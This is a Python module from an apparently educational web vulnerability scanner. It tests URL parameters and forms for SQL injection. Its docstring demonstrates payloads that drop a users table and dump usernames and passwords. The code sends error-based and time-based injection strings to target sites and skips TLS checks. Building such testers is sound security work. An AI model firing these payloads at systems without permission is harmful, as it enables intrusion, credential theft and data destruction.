"""
modules/sqli.py - SQL Injection vulnerability tester

LESSON: SQL Injection is the #1 most exploited web vulnerability.

HOW IT WORKS:
A website has a search box. You type "phones" and it runs:
  SELECT * FROM products WHERE name = 'phones'

Now you type:  phones' OR '1'='1
The query becomes:
  SELECT * FROM products WHERE name = 'phones' OR '1'='1'

'1'='1' is always true, so this returns EVERY row in the database.
You just bypassed the search filter completely.

Even worse, you can type:  ' OR 1=1; DROP TABLE users; --
This deletes the entire users table.

Or:  ' UNION SELECT username,password FROM users --
This dumps all usernames and passwords.

HOW WE DETECT IT:
We send payloads that cause database errors or behavior changes.
If the page responds differently = SQL injection exists.

Three detection techniques:
1. ERROR BASED  - payload causes a visible database error message
2. BOOLEAN BASED - TRUE payload vs FALSE payload give different responses
3. TIME BASED   - payload causes the database to sleep (confirms blind SQLi)
"""

import requests
import time
from urllib.parse import urljoin, urlparse, urlencode, parse_qs
from colorama import Fore, Style

# Payloads that trigger SQL errors or changed behavior
ERROR_PAYLOADS = [
    "'",                    # Single quote - breaks SQL syntax
    "''",                   # Double single quote
    "`",                    # Backtick - MySQL specific
    "' OR '1'='1",         # Classic boolean bypass
    "' OR '1'='1' --",     # With comment to ignore rest of query
    "' OR '1'='1' /*",     # Alternative comment style
    "; SELECT 1 --",        # Statement terminator
    "' AND 1=2 --",        # FALSE condition
]

# Time-based blind SQLi payloads - database sleeps if vulnerable
TIME_PAYLOADS = [
    "'; WAITFOR DELAY '0:0:3' --",   # MSSQL
    "' OR SLEEP(3) --",               # MySQL
    "'; SELECT pg_sleep(3) --",       # PostgreSQL
]

# Error strings that appear in responses when SQLi works
DB_ERROR_SIGNATURES = [
    "sql syntax",
    "mysql_fetch",
    "ora-01756",
    "microsoft ole db",
    "odbc microsoft access",
    "sqlite_exception",
    "pg::syntaxerror",
    "warning: mysql",
    "valid mysql result",
    "mssql_query()",
    "supplied argument is not a valid mysql",
    "unclosed quotation mark",
    "you have an error in your sql syntax",
    "quoted string not properly terminated",
    "sqlstate",
    "syntax error",
    "mysql error",
    "database error",
]

def has_db_error(response_text):
    """Check if response contains database error messages."""
    text_lower = response_text.lower()
    for sig in DB_ERROR_SIGNATURES:
        if sig in text_lower:
            return sig
    return None

def test_url_params(url, session):
    """
    Test URL parameters for SQL injection.
    Example: /search?q=phones&cat=1
    We test each parameter: q and cat separately.

    LESSON: We test one parameter at a time, keeping others normal.
    This isolates which parameter is vulnerable.
    """
    findings = []
    parsed   = urlparse(url)
    params   = parse_qs(parsed.query)

    if not params:
        return findings

    for param_name in params:
        original_value = params[param_name][0]

        for payload in ERROR_PAYLOADS:
            test_params = dict(params)
            test_params[param_name] = payload

            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"

            try:
                resp = session.get(test_url, timeout=8, verify=False)
                error = has_db_error(resp.text)

                if error:
                    print(f"  {Fore.RED}[!!!] SQL INJECTION FOUND!{Style.RESET_ALL}")
                    print(f"        URL      : {url}")
                    print(f"        Parameter: {param_name}")
                    print(f"        Payload  : {payload}")
                    print(f"        Evidence : '{error}' found in response")
                    findings.append({
                        "type":      "SQL Injection",
                        "severity":  "CRITICAL",
                        "url":       url,
                        "parameter": param_name,
                        "payload":   payload,
                        "evidence":  error,
                        "method":    "GET"
                    })
                    break  # Found - move to next parameter

            except Exception:
                pass

    return findings

def test_form(form, session):
    """
    Test an HTML form for SQL injection.
    We fill every text input with our payload and submit.

    LESSON: Forms send data via POST (like login pages).
    We inject into every field because we don't know which
    one hits the database. Username? Password? Both?
    """
    findings = []
    action   = form["action"]
    method   = form["method"]

    for payload in ERROR_PAYLOADS:
        # Build form data - inject payload into all text fields
        form_data = {}
        for inp in form["inputs"]:
            name = inp.get("name", "")
            if not name:
                continue
            itype = inp.get("type", "text").lower()
            if itype in ("text", "search", "email", "password", "number", ""):
                form_data[name] = payload
            elif itype == "hidden":
                form_data[name] = inp.get("value", "1")
            elif itype == "submit":
                form_data[name] = inp.get("value", "Submit")

        if not form_data:
            continue

        try:
            if method == "post":
                resp = session.post(action, data=form_data, timeout=8, verify=False)
            else:
                resp = session.get(action, params=form_data, timeout=8, verify=False)

            error = has_db_error(resp.text)
            if error:
                print(f"  {Fore.RED}[!!!] SQL INJECTION in FORM!{Style.RESET_ALL}")
                print(f"        Form URL : {action}")
                print(f"        Method   : {method.upper()}")
                print(f"        Payload  : {payload}")
                print(f"        Evidence : '{error}' in response")
                findings.append({
                    "type":      "SQL Injection",
                    "severity":  "CRITICAL",
                    "url":       action,
                    "parameter": str(list(form_data.keys())),
                    "payload":   payload,
                    "evidence":  error,
                    "method":    method.upper()
                })
                break

        except Exception:
            pass

    return findings

def run_sqli_scan(pages, forms):
    """Run SQL injection tests across all discovered pages and forms."""
    findings = []
    session  = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (compatible; webprobe/1.0)"
    })

    print(f"  {Fore.CYAN}[*]{Style.RESET_ALL} Testing {len(pages)} pages for SQL injection...")

    # Test URL parameters
    for page in pages:
        if page.get("params"):
            result = test_url_params(page["url"], session)
            findings.extend(result)

    # Test forms
    print(f"  {Fore.CYAN}[*]{Style.RESET_ALL} Testing {len(forms)} forms for SQL injection...")
    for form in forms:
        result = test_form(form, session)
        findings.extend(result)

    if not findings:
        print(f"  {Fore.YELLOW}[-]{Style.RESET_ALL} No SQL injection found via error-based detection")
    else:
        print(f"\n  {Fore.RED}[!!!] {len(findings)} SQL injection vulnerability(s) found!{Style.RESET_ALL}")

    return findings
